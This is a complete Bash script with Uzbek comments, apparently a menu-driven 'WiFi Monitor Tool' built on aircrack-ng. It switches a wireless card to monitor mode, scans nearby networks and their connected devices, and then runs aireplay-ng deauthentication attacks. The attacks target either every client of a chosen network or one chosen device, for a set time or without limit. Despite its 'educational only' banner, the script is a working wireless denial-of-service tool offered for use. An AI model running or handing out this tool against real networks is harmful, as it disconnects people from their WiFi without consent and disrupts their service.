#!/bin/bash

# Ranglar
RED='\033[0;31m'
GREEN='\033[0;32m'
BLUE='\033[0;34m'
YELLOW='\033[1;33m'
NC='\033[0m' # Rangsiz

# Log fayl
LOG_FILE="logs.txt"

# Log yozish funksiyasi
function log_message() {
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] $1" >> $LOG_FILE
}

# Banner
function show_banner() {
    clear
    echo -e "${BLUE}"
    echo "╔══════════════════════════════════════╗"
    echo "║           WiFi Monitor Tool          ║"
    echo "║        Faqat ta'limiy maqsadda!      ║"
    echo "╚══════════════════════════════════════╝"
    echo -e "${NC}"
}

# Root tekshirish
function check_root() {
    if [[ $EUID -ne 0 ]]; then
        echo -e "${RED}Bu scriptni sudo bilan ishga tushiring!${NC}"
        log_message "ERROR: Script sudo siz ishga tushirildi"
        exit 1
    fi
    log_message "INFO: Script sudo bilan ishga tushirildi"
}

# Kerakli dasturlar tekshirish
function check_tools() {
    echo -e "${YELLOW}Kerakli dasturlarni tekshirish...${NC}"
    log_message "INFO: Dasturlar tekshirilmoqda"
    
    if ! command -v airmon-ng &> /dev/null; then
        echo -e "${RED}aircrack-ng paketi topilmadi! O'rnatish: sudo apt install aircrack-ng${NC}"
        log_message "ERROR: aircrack-ng topilmadi"
        exit 1
    fi
    
    if ! command -v airodump-ng &> /dev/null; then
        echo -e "${RED}airodump-ng topilmadi!${NC}"
        log_message "ERROR: airodump-ng topilmadi"
        exit 1
    fi
    
    if ! command -v aireplay-ng &> /dev/null; then
        echo -e "${RED}aireplay-ng topilmadi!${NC}"
        log_message "ERROR: aireplay-ng topilmadi"
        exit 1
    fi
    
    echo -e "${GREEN}Barcha dasturlar mavjud!${NC}"
    log_message "INFO: Barcha dasturlar mavjud"
    sleep 1
}

# WiFi interfacelarni ko'rsatish
function show_interfaces() {
    echo -e "${YELLOW}WiFi interfacelar:${NC}"
    airmon-ng | grep -E "(Interface|wlan|wlp)"
    log_message "INFO: WiFi interfacelar ko'rsatildi"
}

# Interface tanlash
function select_interface() {
    show_interfaces
    echo -e "${YELLOW}Interface nomini kiriting (masalan: wlan0):${NC}"
    read -p "Interface: " interface
    
    if [[ -z "$interface" ]]; then
        echo -e "${RED}Interface nomi kiritilmadi!${NC}"
        log_message "ERROR: Interface nomi kiritilmadi"
        exit 1
    fi
    log_message "INFO: Interface tanlandi: $interface"
}

# Monitor modega o'tish
function enable_monitor_mode() {
    echo -e "${YELLOW}Monitor modeni yoqish...${NC}"
    log_message "INFO: Monitor mode yoqilmoqda: $interface"
    
    # Avval interfaceni to'xtatish
    ifconfig $interface down 2>/dev/null
    
    # Monitor modega o'tish
    airmon-ng start $interface > /dev/null 2>&1
    
    # Monitor interface nomini aniqlash
    monitor_interface="${interface}mon"
    if ! iwconfig 2>/dev/null | grep -q "$monitor_interface"; then
        monitor_interface="${interface}"
    fi
    
    # Monitor modeni tekshirish
    if iwconfig $monitor_interface 2>/dev/null | grep -q "Mode:Monitor"; then
        echo -e "${GREEN}Monitor mode yoqildi: $monitor_interface${NC}"
        log_message "SUCCESS: Monitor mode yoqildi: $monitor_interface"
    else
        echo -e "${RED}Monitor mode yoqishda xatolik!${NC}"
        log_message "ERROR: Monitor mode yoqishda xatolik"
        return 1
    fi
    sleep 2
}

# Monitor modeni o'chirish
function disable_monitor_mode() {
    echo -e "${YELLOW}Monitor modeni o'chirish...${NC}"
    log_message "INFO: Monitor mode o'chirilmoqda: $monitor_interface"
    
    airmon-ng stop $monitor_interface > /dev/null 2>&1
    
    # Asosiy interfaceni qayta ishga tushirish
    ifconfig $interface up
    
    echo -e "${GREEN}Monitor mode o'chirildi${NC}"
    log_message "SUCCESS: Monitor mode o'chirildi"
}

# Managed modega qaytish
function enable_managed_mode() {
    echo -e "${YELLOW}Managed modega qaytish...${NC}"
    log_message "INFO: Managed modega qaytilmoqda: $interface"
    
    # Agar monitor mode yoqilgan bo'lsa, uni o'chirish
    if [[ -n "$monitor_interface" ]]; then
        airmon-ng stop $monitor_interface > /dev/null 2>&1
    fi
    
    # Interfaceni qayta ishga tushirish
    ifconfig $interface down
    iwconfig $interface mode managed 2>/dev/null
    ifconfig $interface up
    
    # NetworkManager ni qayta ishga tushirish
    systemctl restart NetworkManager 2>/dev/null || service network-manager restart 2>/dev/null
    
    echo -e "${GREEN}Managed mode yoqildi: $interface${NC}"
    echo -e "${BLUE}WiFi ulanishlar qayta tiklanmoqda...${NC}"
    log_message "SUCCESS: Managed mode yoqildi: $interface"
    sleep 3
}

# WiFi tarmoqlarni skanerlash
function scan_networks() {
    echo -e "${YELLOW}WiFi tarmoqlarni qidiryapman... (15 soniya)${NC}"
    echo -e "${BLUE}Ma'lumotlarni yig'ish uchun kuting...${NC}"
    log_message "INFO: WiFi skanerlash boshlandi"
    
    # Vaqtinchalik fayllarni tozalash
    rm -f temp_scan*.csv temp_scan*.cap temp_scan*.kismet.csv temp_scan*.kismet.netxml 2>/dev/null
    
    # Skanerlash jarayonini ko'rsatish
    timeout 15s airodump-ng $monitor_interface --write temp_scan --output-format csv > /dev/null 2>&1 &
    scan_pid=$!
    
    # 15 soniya kutish va jarayonni ko'rsatish
    for i in {1..15}; do
        echo -ne "\rSkanerlash: [$i/15] "
        sleep 1
    done
    echo
    
    # Jarayonni to'xtatish
    kill $scan_pid 2>/dev/null
    wait $scan_pid 2>/dev/null
    
    # CSV faylni tekshirish
    csv_file=""
    for file in temp_scan-*.csv; do
        if [[ -f "$file" ]]; then
            csv_file="$file"
            break
        fi
    done
    
    if [[ -n "$csv_file" && -f "$csv_file" ]]; then
        echo -e "${GREEN}Topilgan WiFi tarmoqlar:${NC}"
        echo "----------------------------------------"
        log_message "INFO: WiFi tarmoqlar topildi"
        
        # CSV fayldan ma'lumotlarni o'qish va formatlash
        count=0
        > wifi_list.txt
        
        while IFS=',' read -r bssid first_seen last_seen channel speed privacy cipher auth power beacons iv lan_ip id_length essid key; do
            # Bo'sh qatorlarni o'tkazib yuborish
            if [[ -z "$bssid" || "$bssid" == "BSSID" ]]; then
                continue
            fi
            
            # ESSID ni tozalash
            essid=$(echo "$essid" | sed 's/^[[:space:]]*//;s/[[:space:]]*$//' | tr -d '"')
            bssid=$(echo "$bssid" | sed 's/^[[:space:]]*//;s/[[:space:]]*$//')
            channel=$(echo "$channel" | sed 's/^[[:space:]]*//;s/[[:space:]]*$//')
            
            # Agar ESSID bo'sh bo'lsa, o'tkazib yuborish
            if [[ -n "$essid" && -n "$bssid" && "$essid" != " " ]]; then
                count=$((count + 1))
                echo "$count. $essid (Kanal:$channel) [$bssid]"
                echo "$count,$bssid,$channel,$essid" >> wifi_list.txt
            fi
        done < "$csv_file"
        
        if [[ $count -gt 0 ]]; then
            log_message "SUCCESS: $count ta WiFi topildi"
            return 0
        else
            echo -e "${RED}Hech qanday WiFi topilmadi!${NC}"
            log_message "WARNING: Hech qanday WiFi topilmadi"
            return 1
        fi
    else
        echo -e "${RED}WiFi tarmoqlar topilmadi!${NC}"
        log_message "ERROR: WiFi skanerlashda xatolik"
        return 1
    fi
}

# Deauth vaqtini so'rash
function get_attack_duration() {
    echo -e "${YELLOW}Deauth attack vaqtini kiriting:${NC}"
    echo "1. 1 daqiqa"
    echo "2. 5 daqiqa" 
    echo "3. 10 daqiqa"
    echo "4. 30 daqiqa"
    echo "5. 1 soat"
    echo "6. Cheksiz (Ctrl+C bilan to'xtatish)"
    echo
    read -p "Tanlovingiz (1-6): " time_choice
    
    case $time_choice in
        1) attack_duration=60 ;;
        2) attack_duration=300 ;;
        3) attack_duration=600 ;;
        4) attack_duration=1800 ;;
        5) attack_duration=3600 ;;
        6) attack_duration=0 ;;
        *) 
            echo -e "${RED}Noto'g'ri tanlov! 5 daqiqa tanlanadi.${NC}"
            attack_duration=300
            ;;
    esac
    
    if [[ $attack_duration -eq 0 ]]; then
        echo -e "${YELLOW}Cheksiz attack tanlandi${NC}"
        log_message "INFO: Cheksiz attack tanlandi"
    else
        echo -e "${YELLOW}Attack vaqti: $((attack_duration/60)) daqiqa${NC}"
        log_message "INFO: Attack vaqti: $((attack_duration/60)) daqiqa"
    fi
}

# WiFi tanlash
function select_wifi() {
    echo -e "${YELLOW}Hujum qilinadigan WiFi raqamini tanlang:${NC}"
    read -p "WiFi raqami: " wifi_choice
    
    # Tanlangan WiFi ma'lumotlarini olish
    if [[ ! "$wifi_choice" =~ ^[0-9]+$ ]] || [[ $wifi_choice -lt 1 ]]; then
        echo -e "${RED}Noto'g'ri tanlov!${NC}"
        log_message "ERROR: Noto'g'ri WiFi tanlovi: $wifi_choice"
        return 1
    fi
    
    # WiFi ma'lumotlarini fayldan olish
    wifi_info=$(sed -n "${wifi_choice}p" wifi_list.txt)
    if [[ -z "$wifi_info" ]]; then
        echo -e "${RED}Noto'g'ri tanlov!${NC}"
        log_message "ERROR: WiFi topilmadi: $wifi_choice"
        return 1
    fi
    
    target_bssid=$(echo "$wifi_info" | cut -d',' -f2)
    target_channel=$(echo "$wifi_info" | cut -d',' -f3)
    target_essid=$(echo "$wifi_info" | cut -d',' -f4)
    
    echo -e "${GREEN}Tanlangan: $target_essid${NC}"
    echo -e "${YELLOW}BSSID: $target_bssid${NC}"
    echo -e "${YELLOW}Kanal: $target_channel${NC}"
    log_message "INFO: WiFi tanlandi: $target_essid ($target_bssid)"
    return 0
}

# Deauth attack (barcha qurilmalarga)
function deauth_all_devices() {
    if scan_networks && select_wifi; then
        get_attack_duration
        echo -e "${YELLOW}Barcha qurilmalarga deauth attack boshlanmoqda...${NC}"
        log_message "INFO: Deauth attack boshlandi: $target_essid"
        
        if [[ $attack_duration -eq 0 ]]; then
            echo -e "${RED}To'xtatish uchun Ctrl+C bosing${NC}"
        else
            echo -e "${YELLOW}Attack $((attack_duration/60)) daqiqa davom etadi${NC}"
        fi
        
        # Kanalga moslashtirish
        iwconfig $monitor_interface channel $target_channel 2>/dev/null
        
        # Deauth attack
        if [[ $attack_duration -eq 0 ]]; then
            aireplay-ng --deauth 0 -a $target_bssid $monitor_interface
        else
            timeout ${attack_duration}s aireplay-ng --deauth 0 -a $target_bssid $monitor_interface
            echo -e "${GREEN}Attack tugadi!${NC}"
            log_message "SUCCESS: Deauth attack tugadi: $target_essid"
        fi
    fi
}

# Qurilmalarni skanerlash
function scan_devices() {
    echo -e "${YELLOW}Qurilmalarni qidiryapman...${NC}"
    log_message "INFO: Qurilmalar skanerlash boshlandi: $target_essid"
    
    # Kanalga moslashtirish
    iwconfig $monitor_interface channel $target_channel 2>/dev/null
    
    # Vaqtinchalik fayllarni tozalash
    rm -f device_scan*.csv device_scan*.cap device_scan*.kismet.csv device_scan*.kismet.netxml 2>/dev/null
    
    # Qurilmalarni skanerlash
    echo -e "${BLUE}Qurilmalarni qidiryapman...${NC}"
    timeout 15s airodump-ng -c $target_channel --bssid $target_bssid $monitor_interface --write device_scan --output-format csv > /dev/null 2>&1 &
    scan_pid=$!
    
    # 15 soniya kutish
    for i in {1..15}; do
        echo -ne "\rQurilmalar skaneri: [$i/15] "
        sleep 1
    done
    echo
    
    kill $scan_pid 2>/dev/null
    wait $scan_pid 2>/dev/null
    
    # CSV faylni topish
    csv_file=""
    for file in device_scan-*.csv; do
        if [[ -f "$file" ]]; then
            csv_file="$file"
            break
        fi
    done
    
    if [[ -n "$csv_file" && -f "$csv_file" ]]; then
        echo -e "${GREEN}Topilgan qurilmalar:${NC}"
        echo "----------------------------------------"
        
        # Mijozlarni qidirish
        count=0
        > device_list.txt
        
        # CSV faylni o'qish
        client_section=0
        while IFS=',' read -r line; do
            if [[ "$line" == *"Station MAC"* ]]; then
                client_section=1
                continue
            fi
            
            if [[ $client_section -eq 1 ]]; then
                station_mac=$(echo "$line" | cut -d',' -f1 | sed 's/^[[:space:]]*//;s/[[:space:]]*$//')
                bssid=$(echo "$line" | cut -d',' -f6 | sed 's/^[[:space:]]*//;s/[[:space:]]*$//')
                
                if [[ -n "$station_mac" && "$bssid" == "$target_bssid" ]]; then
                    count=$((count + 1))
                    echo "$count. $station_mac"
                    echo "$count,$station_mac" >> device_list.txt
                fi
            fi
        done < "$csv_file"
        
        if [[ $count -gt 0 ]]; then
            log_message "SUCCESS: $count ta qurilma topildi"
            return 0
        else
            echo -e "${RED}Hech qanday qurilma topilmadi!${NC}"
            log_message "WARNING: Hech qanday qurilma topilmadi"
            return 1
        fi
    else
        echo -e "${RED}Qurilmalarni skanerlashda xatolik!${NC}"
        log_message "ERROR: Qurilmalar skanerlashda xatolik"
        return 1
    fi
}

# Ma'lum qurilmaga deauth attack
function deauth_specific_device() {
    if scan_networks && select_wifi && scan_devices; then
        get_attack_duration
        echo -e "${YELLOW}Hujum qilinadigan qurilma raqamini tanlang:${NC}"
        read -p "Qurilma raqami: " device_choice
        
        device_info=$(sed -n "${device_choice}p" device_list.txt)
        if [[ -z "$device_info" ]]; then
            echo -e "${RED}Noto'g'ri tanlov!${NC}"
            log_message "ERROR: Noto'g'ri qurilma tanlovi: $device_choice"
            return 1
        fi
        
        target_device=$(echo "$device_info" | cut -d',' -f2)
        
        echo -e "${GREEN}Tanlangan qurilma: $target_device${NC}"
        echo -e "${YELLOW}Deauth attack boshlanmoqda...${NC}"
        log_message "INFO: Ma'lum qurilmaga deauth attack: $target_device"
        
        if [[ $attack_duration -eq 0 ]]; then
            echo -e "${RED}To'xtatish uchun Ctrl+C bosing${NC}"
        else
            echo -e "${YELLOW}Attack $((attack_duration/60)) daqiqa davom etadi${NC}"
        fi
        
        # Ma'lum qurilmaga deauth attack
        if [[ $attack_duration -eq 0 ]]; then
            aireplay-ng --deauth 0 -a $target_bssid -c $target_device $monitor_interface
        else
            timeout ${attack_duration}s aireplay-ng --deauth 0 -a $target_bssid -c $target_device $monitor_interface
            echo -e "${GREEN}Attack tugadi!${NC}"
            log_message "SUCCESS: Ma'lum qurilmaga deauth attack tugadi: $target_device"
        fi
    fi
}

# Monitor mode menyusi
function monitor_menu() {
    while true; do
        show_banner
        echo -e "${GREEN}Monitor Mode yoqilgan: $monitor_interface${NC}"
        echo
        echo "1. Barcha qurilmalarga Deauth Attack"
        echo "2. Ma'lum qurilmaga Deauth Attack"
        echo "3. Orqaga qaytish"
        echo
        read -p "Tanlovingiz: " monitor_choice
        
        case $monitor_choice in
            1)
                deauth_all_devices
                read -p "Davom etish uchun Enter bosing..."
                ;;
            2)
                deauth_specific_device
                read -p "Davom etish uchun Enter bosing..."
                ;;
            3)
                disable_monitor_mode
                break
                ;;
            *)
                echo -e "${RED}Noto'g'ri tanlov!${NC}"
                sleep 1
                ;;
        esac
    done
}

# Asosiy menyu
function main_menu() {
    while true; do
        show_banner
        echo "1. Monitor Mode yoqish"
        echo "2. Managed Mode (Normal WiFi)"
        echo "3. Chiqish"
        echo
        read -p "Tanlovingiz: " choice
        
        case $choice in
            1)
                select_interface
                if enable_monitor_mode; then
                    monitor_menu
                else
                    echo -e "${RED}Monitor mode yoqishda xatolik!${NC}"
                    read -p "Davom etish uchun Enter bosing..."
                fi
                ;;
            2)
                select_interface
                enable_managed_mode
                read -p "Davom etish uchun Enter bosing..."
                ;;
            3)
                # Tozalash
                rm -f temp_scan*.csv device_scan*.csv wifi_list.txt device_list.txt 2>/dev/null
                rm -f temp_scan*.cap device_scan*.cap temp_scan*.kismet.csv device_scan*.kismet.csv 2>/dev/null
                rm -f temp_scan*.kismet.netxml device_scan*.kismet.netxml 2>/dev/null
                echo -e "${GREEN}Dastur tugatildi!${NC}"
                log_message "INFO: Dastur tugatildi"
                exit 0
                ;;
            *)
                echo -e "${RED}Noto'g'ri tanlov!${NC}"
                sleep 1
                ;;
        esac
    done
}

# Scriptni to'xtatishda tozalash
function cleanup() {
    echo -e "\n${YELLOW}Tozalanmoqda...${NC}"
    log_message "INFO: Cleanup boshlandi"
    
    # Monitor modeni o'chirish
    if [[ -n "$monitor_interface" ]]; then
        disable_monitor_mode
    fi
    
    # Vaqtinchalik fayllarni o'chirish
    rm -f temp_scan*.csv device_scan*.csv wifi_list.txt device_list.txt 2>/dev/null
    rm -f temp_scan*.cap device_scan*.cap temp_scan*.kismet.csv device_scan*.kismet.csv 2>/dev/null
    rm -f temp_scan*.kismet.netxml device_scan*.kismet.netxml 2>/dev/null
    
    echo -e "${GREEN}Dastur tugatildi!${NC}"
    log_message "INFO: Dastur to'xtatildi"
    exit 0
}

# Signal handlerlar
trap cleanup SIGINT SIGTERM

# Asosiy dastur
function main() {
    # Log faylni yaratish
    if [[ ! -f "$LOG_FILE" ]]; then
        touch "$LOG_FILE"
        echo "WiFi Monitor Tool - Log fayl yaratildi: $(date)" > "$LOG_FILE"
    fi
    
    log_message "INFO: Dastur ishga tushirildi"
    check_root
    check_tools
    main_menu
}

# Dasturni ishga tushirish
main
